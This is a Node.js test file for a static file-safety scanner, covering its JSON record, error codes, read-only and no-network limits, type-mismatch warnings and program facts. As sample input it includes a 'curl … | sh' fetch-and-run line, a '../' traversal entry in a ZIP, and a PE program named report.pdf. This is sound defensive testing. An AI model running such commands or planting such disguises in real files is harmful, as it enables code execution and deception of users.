// Tests of safety-scan.mjs: the command line, the record, the limits, and rules (a) and (b).
// The content rules (c) to (e): safety-scan-content.test.mjs. Rule (f): safety-scan-zip.test.mjs.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import childProcess, { spawn, spawnSync } from 'node:child_process';
import * as childNamespace from 'node:child_process';
import crypto from 'node:crypto';
import dgram from 'node:dgram';
import dns from 'node:dns';
import fs from 'node:fs';
import fsPromises from 'node:fs/promises';
import { syncBuiltinESMExports } from 'node:module';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import tls from 'node:tls';
import { fileURLToPath } from 'node:url';
import { main } from '../skills/rea/scripts/safety-scan.mjs';
import { makeFinding } from '../skills/rea/scripts/lib/scan-common.mjs';
import { BLOCK_BYTES } from '../skills/rea/scripts/lib/scan-content.mjs';
import { typeFindings } from '../skills/rea/scripts/lib/scan-type.mjs';

const SCRIPTS_DIR = fileURLToPath(new URL('../skills/rea/scripts/', import.meta.url));
const SCRIPT = path.join(SCRIPTS_DIR, 'safety-scan.mjs');
const PACKAGE = JSON.parse(fs.readFileSync(new URL('../package.json', import.meta.url), 'utf8'));
const MIB = 1024 * 1024;
const LIMIT_BYTES = 64 * MIB;
const LIMITS = ['The scan looks for warning signs only. It cannot prove that a file is safe.'];
const EXAMINED = 'first 4096 bytes for the type; all bytes for the digest; the first 64 MiB for '
  + 'entropy, strings and hidden characters; the file name';
const NOT_DECODED = 'compressed, encrypted or encoded content was not decoded';
const CUT = 'the bytes after the first 64 MiB (67108864 bytes) were not examined for entropy, '
  + 'strings and hidden characters';
const UNSAFE_MESSAGE =
  'network and device paths are not allowed; copy the file to a local folder';
const BS = '\\';

/**
 * Runs the script as a child process. A run that takes longer than 60 seconds is stopped.
 * @param {string[]} args
 * @returns {{status: number, stdout: string, stderr: string}}
 */
function runScript(args) {
  return spawnSync(process.execPath, [SCRIPT, ...args], { encoding: 'utf8', timeout: 60000 });
}

/**
 * Calls `fn` with a new temporary folder and removes the folder afterwards.
 * @param {(dir: string) => Promise<void> | void} fn
 * @returns {Promise<void>}
 */
async function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'refactor-test-'));
  try {
    await fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

/**
 * Writes `bytes` to a file named `name` in `dir`, scans it with main() and returns the record.
 * @param {string} dir
 * @param {string} name
 * @param {Uint8Array | string} bytes
 * @returns {Promise<object>}
 */
async function scanFile(dir, name, bytes) {
  const filePath = path.join(dir, name);
  fs.writeFileSync(filePath, bytes);
  const { exitCode, output } = await main([filePath]);
  assert.strictEqual(exitCode, 0, output);
  return JSON.parse(output);
}

/**
 * The findings of one rule.
 * @param {object[]} findings
 * @param {string} rule
 * @returns {object[]}
 */
function ofRule(findings, rule) {
  return findings.filter((finding) => finding.rule === rule);
}

/**
 * Bytes that look random and are the same in every run (SHA-256 of a counter).
 * @param {number} length
 * @param {string} [seed]
 * @returns {Buffer}
 */
function pseudoRandom(length, seed = 'block') {
  const parts = [];
  for (let i = 0; parts.length * 32 < length; i++) {
    parts.push(crypto.createHash('sha256').update(`${seed} ${i}`).digest());
  }
  return Buffer.concat(parts).subarray(0, length);
}

/**
 * The start of a 64-bit little-endian ELF executable for x86-64 (64 bytes).
 * @returns {Buffer}
 */
function elfBytes() {
  const bytes = Buffer.alloc(64);
  bytes.set([0x7f, 0x45, 0x4c, 0x46, 2, 1], 0);
  bytes.writeUInt16LE(2, 16);
  bytes.writeUInt16LE(62, 18);
  return bytes;
}

/**
 * The start of a PE32+ program for x86-64 (512 bytes).
 * @returns {Buffer}
 */
function peBytes() {
  const bytes = Buffer.alloc(512);
  bytes.set([0x4d, 0x5a], 0);
  bytes.writeUInt32LE(64, 0x3c);
  bytes.set([0x50, 0x45, 0, 0], 64);
  bytes.writeUInt16LE(0x8664, 68);
  bytes.writeUInt16LE(0x0022, 86);
  bytes.writeUInt16LE(0x20b, 88);
  return bytes;
}

/**
 * Builds a ZIP archive. The local headers hold no data: the scan reads the central directory
 * only. With `zip64`, every entry keeps its sizes in a ZIP64 extra field and the archive has a
 * ZIP64 end record.
 * @param {{name: string, compressed: number, uncompressed: number, utf8?: boolean}[]} entries
 * @param {{zip64?: boolean}} [options]
 * @returns {Buffer}
 */
function buildZip(entries, { zip64 = false } = {}) {
  const parts = [];
  const centrals = [];
  let offset = 0;
  for (const entry of entries) {
    const name = Buffer.from(entry.name, entry.utf8 ? 'utf8' : 'latin1');
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(name.length, 26);
    parts.push(local, name);
    const extra = Buffer.alloc(zip64 ? 20 : 0);
    if (zip64) {
      extra.writeUInt16LE(0x0001, 0);
      extra.writeUInt16LE(16, 2);
      extra.writeBigUInt64LE(BigInt(entry.uncompressed), 4);
      extra.writeBigUInt64LE(BigInt(entry.compressed), 12);
    }
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(45, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(entry.utf8 ? 0x0800 : 0, 8);
    central.writeUInt16LE(8, 10);
    central.writeUInt32LE(zip64 ? 0xffffffff : entry.compressed, 20);
    central.writeUInt32LE(zip64 ? 0xffffffff : entry.uncompressed, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt16LE(extra.length, 30);
    central.writeUInt32LE(offset, 42);
    centrals.push(central, name, extra);
    offset += local.length + name.length;
  }
  const directory = Buffer.concat(centrals);
  parts.push(directory);
  if (zip64) {
    const record = Buffer.alloc(56);
    record.writeUInt32LE(0x06064b50, 0);
    record.writeBigUInt64LE(44n, 4);
    record.writeUInt16LE(45, 12);
    record.writeUInt16LE(45, 14);
    record.writeBigUInt64LE(BigInt(entries.length), 24);
    record.writeBigUInt64LE(BigInt(entries.length), 32);
    record.writeBigUInt64LE(BigInt(directory.length), 40);
    record.writeBigUInt64LE(BigInt(offset), 48);
    const locator = Buffer.alloc(20);
    locator.writeUInt32LE(0x07064b50, 0);
    locator.writeBigUInt64LE(BigInt(offset + directory.length), 8);
    locator.writeUInt32LE(1, 16);
    parts.push(record, locator);
  }
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(zip64 ? 0xffff : entries.length, 8);
  end.writeUInt16LE(zip64 ? 0xffff : entries.length, 10);
  end.writeUInt32LE(zip64 ? 0xffffffff : directory.length, 12);
  end.writeUInt32LE(zip64 ? 0xffffffff : offset, 16);
  parts.push(end);
  return Buffer.concat(parts);
}

// --- the command line and the record ---

test('a text file without signs gives the verdict no-signs and the whole record', async () => {
  await withTempDir((dir) => {
    const filePath = path.join(dir, 'sample.txt');
    const content = 'hello, world\n';
    fs.writeFileSync(filePath, content);
    const r = runScript([filePath]);
    assert.strictEqual(r.status, 0);
    assert.strictEqual(r.stderr, '');
    assert.strictEqual(r.stdout.endsWith('}\n'), true);
    assert.strictEqual(r.stdout.split('\n').length, 2);
    const out = JSON.parse(r.stdout);
    assert.strictEqual(out.schema, 'refactor.evidence/1');
    assert.match(out.id, /^ev_[0-9a-f]{32}$/);
    assert.deepStrictEqual(out.subject, {
      name: 'sample.txt',
      sha256: crypto.createHash('sha256').update(content).digest('hex'),
      size_bytes: content.length,
    });
    assert.deepStrictEqual(out.tool,
      { name: 'safety-scan', version: PACKAGE.version, engine: null });
    assert.strictEqual(out.operation, 'scan');
    assert.deepStrictEqual(out.parameters, {});
    assert.strictEqual(out.confidence, 'inferred');
    assert.deepStrictEqual(out.result,
      { verdict: 'no-signs', type: 'text', size_bytes: content.length, findings: [] });
    assert.deepStrictEqual(out.coverage,
      { examined: EXAMINED, not_examined: [NOT_DECODED], truncated: false, next_cursor: null });
    assert.deepStrictEqual(out.limits, LIMITS);
  });
});

test('a fact alone gives no-signs, and a warning gives warnings', async () => {
  await withTempDir(async (dir) => {
    const plain = await scanFile(dir, 'prog', elfBytes());
    assert.strictEqual(plain.result.verdict, 'no-signs');
    assert.deepStrictEqual(plain.result.findings, [makeFinding('program', 'fact', 'file', 1,
      'the file is a Linux or Unix program or library (ELF)')]);
    const marked = await scanFile(dir, 'prog2',
      Buffer.concat([elfBytes(), Buffer.from(' WriteProcessMemory ')]));
    assert.strictEqual(marked.result.verdict, 'warnings');
    assert.deepStrictEqual(marked.result.findings.map((finding) => finding.rule),
      ['program', 'injection-name']);
  });
});

test('the verdict is never safe, and limits always holds the sentence', async () => {
  await withTempDir(async (dir) => {
    const records = [
      await scanFile(dir, 'a.txt', 'hello\n'),
      await scanFile(dir, 'empty.txt', ''),
      await scanFile(dir, 'prog', elfBytes()),
      await scanFile(dir, 'a.zip', buildZip([{ name: 'a.txt', compressed: 5, uncompressed: 5 }])),
      await scanFile(dir, 'b.txt', 'see https://get.example.org/a.exe\n'),
    ];
    for (const record of records) {
      assert.ok(['no-signs', 'warnings'].includes(record.result.verdict));
      assert.deepStrictEqual(record.limits, LIMITS);
    }
    assert.strictEqual(records[1].result.type, 'empty');
    assert.strictEqual(records[4].result.verdict, 'warnings');
  });
});

test('--show-path adds the path, and by default no folder path is printed', async () => {
  await withTempDir((dir) => {
    const filePath = path.join(dir, 'sample.txt');
    fs.writeFileSync(filePath, 'hello\n');
    const plain = runScript([filePath]);
    assert.strictEqual(plain.status, 0);
    assert.strictEqual('path' in JSON.parse(plain.stdout).subject, false);
    assert.strictEqual(plain.stdout.includes(path.basename(dir)), false);
    const shown = runScript([filePath, '--show-path']);
    assert.strictEqual(shown.status, 0);
    assert.strictEqual(JSON.parse(shown.stdout).subject.path, path.resolve(filePath));
  });
});

test('--pretty prints more than one line, also for an error record', async () => {
  await withTempDir((dir) => {
    const filePath = path.join(dir, 'sample.txt');
    fs.writeFileSync(filePath, 'hello\n');
    const pretty = runScript([filePath, '--pretty']);
    assert.strictEqual(pretty.status, 0);
    assert.ok(pretty.stdout.trim().split('\n').length > 1);
    assert.strictEqual(JSON.parse(pretty.stdout).subject.name, 'sample.txt');
    for (const args of [['--pretty'], ['--nope', '--pretty']]) {
      const r = runScript(args);
      assert.strictEqual(r.status, 2);
      assert.ok(r.stdout.trim().split('\n').length > 1);
      assert.strictEqual(JSON.parse(r.stdout).error.code, 'usage');
    }
  });
});

test('--help prints the use text', () => {
  const r = runScript(['--help']);
  assert.strictEqual(r.status, 0);
  assert.ok(r.stdout.startsWith('Use: node safety-scan.mjs <path> [--show-path] [--pretty]'));
  assert.ok(r.stdout.includes('never runs it'));
  assert.ok(r.stdout.includes(
    'Exit codes: 0 success (also with warnings), 1 the output could not be written, 2 error.'));
});

test('usage errors: no path, two paths, an unknown option and an empty path', () => {
  for (const args of [[], ['a.bin', 'b.bin'], ['--nope']]) {
    const r = runScript(args);
    assert.strictEqual(r.status, 2);
    assert.strictEqual(r.stderr, '');
    assert.strictEqual(JSON.parse(r.stdout).error.code, 'usage');
  }
  const empty = runScript(['']);
  assert.strictEqual(empty.status, 2);
  assert.deepStrictEqual(JSON.parse(empty.stdout),
    { schema: 'refactor.error/1', error: { code: 'usage', message: 'the file path is empty' } });
});

test('not_found and is_directory, without the folder path', async () => {
  await withTempDir((dir) => {
    const cases = [[path.join(dir, 'missing.bin'), 'not_found'], [dir, 'is_directory']];
    for (const [target, code] of cases) {
      const r = runScript([target]);
      assert.strictEqual(r.status, 2);
      assert.strictEqual(r.stderr, '');
      assert.strictEqual(JSON.parse(r.stdout).error.code, code);
      assert.strictEqual(r.stdout.includes(path.basename(dir)), false);
    }
  });
});

test('unsafe_path for network and device paths', () => {
  const targets = [BS + BS + 'host' + BS + 'share' + BS + 'sample.bin', '//host/share/sample.bin'];
  for (const target of targets) {
    const r = runScript([target]);
    assert.strictEqual(r.status, 2);
    assert.deepStrictEqual(JSON.parse(r.stdout).error,
      { code: 'unsafe_path', message: UNSAFE_MESSAGE });
  }
});

test('unreadable for a path that no system accepts', async () => {
  // A command line cannot hold a zero byte, so this case calls main() directly.
  const { exitCode, output } = await main(['sample' + String.fromCharCode(0) + '.bin']);
  assert.strictEqual(exitCode, 2);
  assert.deepStrictEqual(JSON.parse(output),
    { schema: 'refactor.error/1',
      error: { code: 'unreadable', message: 'the file cannot be read' } });
});

test('a file that changes after its size was read gives no wrong record', async () => {
  await withTempDir(async (dir) => {
    const filePath = path.join(dir, 'growing.txt');
    fs.writeFileSync(filePath, 'hello, world\n');
    // main() asks for the file size at once. The loop below keeps this thread busy, so the
    // answer (13 bytes) is ready before the file grows and main() reads the bytes after it.
    const pending = main([filePath]);
    const end = Date.now() + 300;
    while (Date.now() < end) {
      // wait
    }
    fs.appendFileSync(filePath, 'more');
    const { exitCode, output } = await pending;
    const out = JSON.parse(output);
    if (exitCode === 0) {
      // Only when the size request was very slow and saw the new file.
      assert.strictEqual(out.subject.size_bytes, 17);
      assert.strictEqual(out.subject.sha256,
        crypto.createHash('sha256').update('hello, world\nmore').digest('hex'));
    } else {
      assert.strictEqual(exitCode, 2);
      assert.deepStrictEqual(out.error,
        { code: 'unreadable', message: 'the file changed while it was read' });
    }
  });
});

test('a reader that closes stdout early gets no stack trace on stderr', { timeout: 60000 },
  async () => {
    await withTempDir(async (dir) => {
      const filePath = path.join(dir, 'sample.txt');
      fs.writeFileSync(filePath, 'hello\n');
      const child = spawn(process.execPath, [SCRIPT, filePath],
        { stdio: ['ignore', 'pipe', 'pipe'] });
      child.stdout.destroy();
      let stderr = '';
      child.stderr.setEncoding('utf8');
      child.stderr.on('data', (text) => {
        stderr += text;
      });
      const exitCode = await new Promise((resolve) => {
        child.on('close', (code) => {
          resolve(code);
        });
      });
      assert.strictEqual(stderr, '');
      assert.strictEqual(exitCode, 0);
    });
  });

test('an output that cannot be written gives exit code 1 and nothing on stderr', async () => {
  await withTempDir((dir) => {
    const filePath = path.join(dir, 'sample.txt');
    fs.writeFileSync(filePath, 'hello\n');
    const outPath = path.join(dir, 'stdout.txt');
    fs.writeFileSync(outPath, '');
    // A file that is open for reading only takes no output: the write fails, not with EPIPE.
    const fd = fs.openSync(outPath, 'r');
    try {
      const r = spawnSync(process.execPath, [SCRIPT, filePath],
        { stdio: ['ignore', fd, 'pipe'], encoding: 'utf8', timeout: 60000 });
      assert.strictEqual(r.stderr, '');
      assert.strictEqual(r.status, 1);
    } finally {
      fs.closeSync(fd);
    }
  });
});

test('a file that grows while it is read, or that changed before, gives unreadable at once',
  async () => {
    await withTempDir(async (dir) => {
      const filePath = path.join(dir, 'grows.bin');
      fs.writeFileSync(filePath, 'abcdef');
      const realOpen = fsPromises.open;
      const results = [];
      for (const kind of ['grows', 'other size', 'not a file']) {
        let reads = 0;
        // A stand-in for the open file: its reads never end (after 100 they would, so that a
        // scan without the early stop ends too), and its stat can tell another kind or size.
        fsPromises.open = async (...args) => {
          const handle = await realOpen(...args);
          return {
            stat: async () => {
              const info = await handle.stat();
              if (kind === 'grows') {
                return info;
              }
              return { isFile: () => kind !== 'not a file', size: info.size + 1 };
            },
            read: async (buffer, offset, length) => {
              reads += 1;
              buffer.fill(0x61, offset, offset + length);
              return { bytesRead: reads > 100 ? 0 : length, buffer };
            },
            close: () => handle.close(),
          };
        };
        syncBuiltinESMExports();
        try {
          const { exitCode, output } = await main([filePath]);
          results.push([kind, exitCode, JSON.parse(output).error, reads]);
        } finally {
          fsPromises.open = realOpen;
          syncBuiltinESMExports();
        }
      }
      const changed = { code: 'unreadable', message: 'the file changed while it was read' };
      assert.deepStrictEqual(results, [['grows', 2, changed, 1], ['other size', 2, changed, 0],
        ['not a file', 2, changed, 0]]);
    });
  });

test('coverage.examined names hidden characters for text, and a ZIP directory once it is read',
  async () => {
    await withTempDir(async (dir) => {
      const text = await scanFile(dir, 'a.txt', 'hello\n');
      const binary = await scanFile(dir, 'prog', elfBytes());
      const archive = await scanFile(dir, 'a.zip',
        buildZip([{ name: 'a.txt', compressed: 5, uncompressed: 5 }]));
      const broken = await scanFile(dir, 'b.zip', Buffer.from([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]));
      const base = 'first 4096 bytes for the type; all bytes for the digest; the first 64 MiB for ';
      assert.strictEqual(text.coverage.examined, EXAMINED);
      assert.strictEqual(binary.coverage.examined, base + 'entropy and strings; the file name');
      assert.strictEqual(archive.coverage.examined, base + 'entropy and strings; the file name; '
        + 'the central directory of the ZIP archive');
      assert.strictEqual(broken.coverage.examined, base + 'entropy and strings; the file name');
    });
  });

// --- the limits ---

test('the scan loads no module that can start a process or open a connection', () => {
  const allowed = ['node:crypto', 'node:fs', 'node:fs/promises', 'node:path', 'node:url'];
  // A static import (from '...', or import '...'), a dynamic import and a require call.
  const specifier = new RegExp([/\bfrom\s*['"]([^'"]+)['"]/.source,
    /\bimport\s*\(?\s*['"]([^'"]+)['"]/.source, /\brequire\s*\(\s*['"]([^'"]+)['"]/.source]
    .join('|'), 'g');
  const seen = new Set();
  const builtins = new Set();
  const pending = [SCRIPT];
  while (pending.length > 0) {
    const file = pending.pop();
    if (seen.has(file)) {
      continue;
    }
    seen.add(file);
    const text = fs.readFileSync(file, 'utf8');
    for (const match of text.matchAll(specifier)) {
      const name = match[1] ?? match[2] ?? match[3];
      if (name.startsWith('.')) {
        pending.push(path.resolve(path.dirname(file), name));
      } else {
        builtins.add(name);
      }
    }
  }
  const files = [...seen].map((file) => path.relative(SCRIPTS_DIR, file).split(path.sep).join('/'));
  assert.deepStrictEqual([...builtins].filter((name) => !allowed.includes(name)), []);
  assert.strictEqual(files.includes('lib/run.mjs'), false);
  const own = files.filter((file) => file === 'safety-scan.mjs' || file.startsWith('lib/scan-'));
  assert.deepStrictEqual(own.sort(), ['lib/scan-common.mjs', 'lib/scan-content.mjs',
    'lib/scan-type.mjs', 'lib/scan-zip.mjs', 'safety-scan.mjs']);
  for (const file of own) {
    const text = fs.readFileSync(path.join(SCRIPTS_DIR, file), 'utf8');
    assert.strictEqual(/\b(?:createRequire|getBuiltinModule|dlopen|Worker)\b|process\.binding/
      .test(text), false, file);
  }
});

test('a scan calls no function that starts a process or opens a connection', async () => {
  await withTempDir(async (dir) => {
    const samples = [
      ['a.txt', 'curl -s https://get.example.org/i.sh | sh\nhttp://203.0.113.9/a.exe\n'],
      ['prog', Buffer.concat([elfBytes(), pseudoRandom(BLOCK_BYTES)])],
      ['a.zip', buildZip([{ name: '../a.txt', compressed: 1, uncompressed: 2 * MIB }])],
    ];
    for (const [name, bytes] of samples) {
      fs.writeFileSync(path.join(dir, name), bytes);
    }
    const calls = [];
    const saved = [];
    const watch = (owner, name, label) => {
      const real = owner[name];
      saved.push([owner, name, real]);
      owner[name] = function watched(...args) {
        calls.push(label);
        return real.apply(this, args);
      };
    };
    for (const name of ['spawn', 'spawnSync', 'exec', 'execSync', 'execFile', 'execFileSync',
      'fork']) {
      watch(childProcess, name, `child_process.${name}`);
    }
    watch(net, 'connect', 'net.connect');
    watch(net, 'createConnection', 'net.createConnection');
    watch(net.Socket.prototype, 'connect', 'Socket.connect');
    watch(tls, 'connect', 'tls.connect');
    watch(dgram, 'createSocket', 'dgram.createSocket');
    watch(dns, 'lookup', 'dns.lookup');
    watch(globalThis, 'fetch', 'fetch');
    syncBuiltinESMExports();
    try {
      // The watch reaches the bindings that a module gets from an import.
      assert.notStrictEqual(childNamespace.spawnSync, saved[1][2]);
      for (const [name] of samples) {
        const { exitCode } = await main([path.join(dir, name)]);
        assert.strictEqual(exitCode, 0);
      }
    } finally {
      for (const [owner, name, real] of saved) {
        owner[name] = real;
      }
      syncBuiltinESMExports();
    }
    assert.deepStrictEqual(calls, []);
  });
});

test('a scan writes no file, and opens the file for reading only', async () => {
  await withTempDir(async (dir) => {
    const samples = [
      ['a.txt', 'see http://get.example.org/a.exe\n\u202e\n'],
      ['prog', Buffer.concat([elfBytes(), pseudoRandom(BLOCK_BYTES)])],
      ['a.zip', buildZip([{ name: '../a.txt', compressed: 1, uncompressed: 2 * MIB }])],
    ];
    for (const [name, bytes] of samples) {
      fs.writeFileSync(path.join(dir, name), bytes);
    }
    const listing = () => fs.readdirSync(dir).sort().map((name) => {
      const info = fs.statSync(path.join(dir, name));
      return [name, info.size, info.mtimeMs];
    });
    const before = listing();
    const probe = await fsPromises.open(path.join(dir, 'a.txt'), 'r');
    const handleProto = Object.getPrototypeOf(probe);
    await probe.close();
    const writes = [];
    const opens = [];
    const saved = [];
    const replace = (owner, name, make) => {
      if (typeof owner[name] === 'function') {
        const real = owner[name];
        saved.push([owner, name, real]);
        owner[name] = make(real);
      }
    };
    const writeNames = ['writeFile', 'writeFileSync', 'appendFile', 'appendFileSync',
      'createWriteStream', 'mkdir', 'mkdirSync', 'mkdtemp', 'mkdtempSync', 'rm', 'rmSync',
      'rmdir', 'rmdirSync', 'unlink', 'unlinkSync', 'rename', 'renameSync', 'copyFile',
      'copyFileSync', 'cp', 'cpSync', 'symlink', 'symlinkSync', 'link', 'linkSync', 'truncate',
      'truncateSync', 'ftruncate', 'ftruncateSync', 'write', 'writeSync', 'writev', 'writevSync',
      'chmod', 'chmodSync', 'utimes', 'utimesSync'];
    for (const owner of [fs, fsPromises, handleProto]) {
      for (const name of writeNames) {
        replace(owner, name, (real) => function watched(...args) {
          writes.push(name);
          return real.apply(this, args);
        });
      }
    }
    for (const owner of [fs, fsPromises]) {
      for (const name of ['open', 'openSync']) {
        replace(owner, name, (real) => function watched(...args) {
          opens.push(typeof args[1] === 'string' || typeof args[1] === 'number' ? args[1] : 'r');
          return real.apply(this, args);
        });
      }
    }
    syncBuiltinESMExports();
    try {
      for (const [name] of samples) {
        const { exitCode } = await main([path.join(dir, name)]);
        assert.strictEqual(exitCode, 0);
      }
    } finally {
      for (const [owner, name, real] of saved) {
        owner[name] = real;
      }
      syncBuiltinESMExports();
    }
    assert.deepStrictEqual(writes, []);
    assert.ok(opens.length >= samples.length);
    const { O_WRONLY, O_RDWR, O_CREAT, O_TRUNC, O_APPEND } = fs.constants;
    const readOnly = (flags) => (typeof flags === 'number'
      ? (flags & (O_WRONLY | O_RDWR | O_CREAT | O_TRUNC | O_APPEND)) === 0
      : flags === 'r');
    assert.deepStrictEqual(opens.filter((flags) => !readOnly(flags)), []);
    assert.deepStrictEqual(listing(), before);
  });
});

test('only the first 64 MiB are examined for entropy, strings and hidden characters',
  { timeout: 120000 }, async () => {
    await withTempDir(async (dir) => {
      const filePath = path.join(dir, 'large.txt');
      const fd = fs.openSync(filePath, 'w');
      try {
        // Each byte value equally often: 8 bits per byte, and no hidden character or string.
        const cycle = Buffer.from(Array.from({ length: BLOCK_BYTES }, (_, i) => i % 256));
        const before = Buffer.from(' http://before.example.org/a.exe \u202e ', 'utf8');
        const after = Buffer.from(' http://after.example.org/b.exe \u200b ', 'utf8');
        fs.writeSync(fd, Buffer.alloc(4096, 0x61), 0, 4096, 0);
        fs.writeSync(fd, cycle, 0, cycle.length, LIMIT_BYTES - 2 * BLOCK_BYTES);
        fs.writeSync(fd, before, 0, before.length, LIMIT_BYTES - 1000);
        fs.writeSync(fd, cycle, 0, cycle.length, LIMIT_BYTES);
        fs.writeSync(fd, after, 0, after.length, LIMIT_BYTES + BLOCK_BYTES + 100);
        fs.ftruncateSync(fd, LIMIT_BYTES + 2 * BLOCK_BYTES);
      } finally {
        fs.closeSync(fd);
      }
      const check = async (size, notExamined) => {
        const { exitCode, output } = await main([filePath]);
        assert.strictEqual(exitCode, 0);
        const out = JSON.parse(output);
        assert.strictEqual(out.subject.size_bytes, size);
        assert.strictEqual(out.subject.sha256,
          crypto.createHash('sha256').update(fs.readFileSync(filePath)).digest('hex'));
        assert.strictEqual(out.result.type, 'text');
        assert.deepStrictEqual(out.result.findings.map((f) => [f.rule, f.place, f.count, f.text]), [
          ['high-entropy', `offset ${LIMIT_BYTES - 2 * BLOCK_BYTES}`, 1, null],
          ['web-address', `offset ${LIMIT_BYTES - 999}`, 1, 'http://before.example.org/a.exe'],
          ['hidden-character', `offset ${LIMIT_BYTES - 967}`, 1, null],
        ]);
        assert.ok(out.result.findings[0].note.startsWith('1 of 1024 blocks of 64 KiB'));
        assert.deepStrictEqual(out.coverage.not_examined, notExamined);
      };
      await check(LIMIT_BYTES + 2 * BLOCK_BYTES, [NOT_DECODED, CUT]);
      fs.truncateSync(filePath, LIMIT_BYTES);
      await check(LIMIT_BYTES, [NOT_DECODED]);
    });
  });

test('no text from the file longer than 80 characters is printed', async () => {
  await withTempDir(async (dir) => {
    const marker = 'MARKERTEXTFROMTHEFILE';
    const longUrl = 'http://long.example.org/' + 'a'.repeat(70) + marker + '/tool.exe';
    const text = await scanFile(dir, 'a.txt', `x ${longUrl} y\n`);
    const script = await scanFile(dir, 'run.sh', '#!/usr/bin/' + 'b'.repeat(75) + marker + '\n');
    const archive = await scanFile(dir, 'a.zip',
      buildZip([{ name: '../' + 'c'.repeat(80) + marker, compressed: 1, uncompressed: 1 }]));
    for (const record of [text, script, archive]) {
      const printed = JSON.stringify(record);
      assert.strictEqual(printed.includes(marker), false);
      for (const finding of record.result.findings) {
        assert.ok(finding.text === null || finding.text.length <= 80);
      }
    }
    const shown = [ofRule(text.result.findings, 'web-address')[0],
      ofRule(script.result.findings, 'program')[0], ofRule(archive.result.findings, 'zip-path')[0]];
    for (const finding of shown) {
      assert.strictEqual(finding.text.length, 80);
      assert.strictEqual(finding.text_truncated, true);
    }
    assert.strictEqual(shown[0].text, longUrl.slice(0, 80));
  });
});

// --- rule (a): the type and the name ending ---

test('a type that does not match the name ending is a warning', () => {
  const cases = [
    ['report.pdf', 'pe', 'pdf'],
    ['REPORT.PDF', 'pe', 'pdf'],
    ['notes.txt', 'script', 'txt'],
    ['archive.zip', 'pdf', 'zip'],
    ['photo.gif', 'elf', 'gif'],
    ['song.mp3', 'script', 'mp3'],
    ['report.pdf ', 'pe', 'pdf'],
    ['report.pdf.', 'pe', 'pdf'],
    ['notes.txt\u00a0', 'script', 'txt'],
    ['.pdf', 'pe', 'pdf'],
    ['image.png', 'pe', 'png'],
    ['photo.jpg', 'elf', 'jpg'],
    ['photo.jpeg', 'zip', 'jpeg'],
    ['data.gz', 'pe', 'gz'],
    ['data.tgz', 'zip', 'tgz'],
    ['data.sqlite', 'pe', 'sqlite'],
    ['Main.class', 'zip', 'class'],
    ['tool.exe', 'elf', 'exe'],
    ['libx.so', 'pe', 'so'],
    ['libx.dylib', 'elf', 'dylib'],
    ['run.sh', 'pe', 'sh'],
    ['report.docx', 'pe', 'docx'],
    ['book.epub', 'pdf', 'epub'],
  ];
  for (const [name, type, ending] of cases) {
    const findings = typeFindings(name, type, { interpreter: '/bin/sh' });
    assert.deepStrictEqual(findings[0], makeFinding('type-mismatch', 'warning', 'file', 1,
      `the name ends in .${ending}, but the first bytes show the type ${type}`), name);
  }
});

test('a matching type, an unknown type and a name without a known ending give no warning', () => {
  const cases = [
    ['report.pdf', 'pdf'], ['report.pdf', 'unknown'], ['report.pdf', 'empty'],
    ['photo.gif', 'unknown'], ['photo.gif', 'text'], ['run.sh', 'script'], ['tool.exe', 'mz'],
    ['lib.dylib', 'macho-universal'], ['program', 'elf'], ['.profile', 'script'],
    ['file.', 'pe'], ['data.bin', 'pe'], ['a.tar.gz', 'gzip'],
  ];
  for (const [name, type] of cases) {
    const rules = typeFindings(name, type, { interpreter: '/bin/sh' }).map((f) => f.rule);
    assert.strictEqual(rules.includes('type-mismatch'), false, `${name} ${type}`);
  }
});

test('a .pdf file that is a Windows program gives a type warning and a program fact', async () => {
  await withTempDir(async (dir) => {
    const out = await scanFile(dir, 'report.pdf', peBytes());
    assert.strictEqual(out.result.type, 'pe');
    assert.strictEqual(out.result.verdict, 'warnings');
    assert.deepStrictEqual(out.result.findings, [
      makeFinding('type-mismatch', 'warning', 'file', 1,
        'the name ends in .pdf, but the first bytes show the type pe'),
      makeFinding('program', 'fact', 'file', 1, 'the file is a Windows program or library (PE)'),
    ]);
  });
});

// --- rule (b): programs and scripts ---

test('programs and scripts get a fact line, other types do not', () => {
  const cases = [
    ['pe', 'the file is a Windows program or library (PE)'],
    ['mz', 'the file is a DOS or Windows program (MZ)'],
    ['elf', 'the file is a Linux or Unix program or library (ELF)'],
    ['macho', 'the file is a macOS program or library (Mach-O)'],
    ['macho-universal', 'the file is a macOS program or library for more than one processor '
      + '(Mach-O)'],
    ['java-class', 'the file is compiled Java code (a class file)'],
  ];
  for (const [type, note] of cases) {
    assert.deepStrictEqual(typeFindings('target', type, {}),
      [makeFinding('program', 'fact', 'file', 1, note)], type);
  }
  assert.deepStrictEqual(typeFindings('target', 'script', { interpreter: '/usr/bin/env node' }),
    [makeFinding('program', 'fact', 'file', 1,
      'the file is a script: its first line names the program that runs it', '/usr/bin/env node')]);
  for (const type of ['text', 'zip', 'pdf', 'unknown', 'empty']) {
    assert.deepStrictEqual(typeFindings('target', type, {}), [], type);
  }
});

test('a script file shows its interpreter in the program fact', async () => {
  await withTempDir(async (dir) => {
    const out = await scanFile(dir, 'run.sh', '#!/bin/sh\necho hello\n');
    assert.strictEqual(out.result.verdict, 'no-signs');
    assert.deepStrictEqual(ofRule(out.result.findings, 'program')[0].text, '/bin/sh');
  });
});
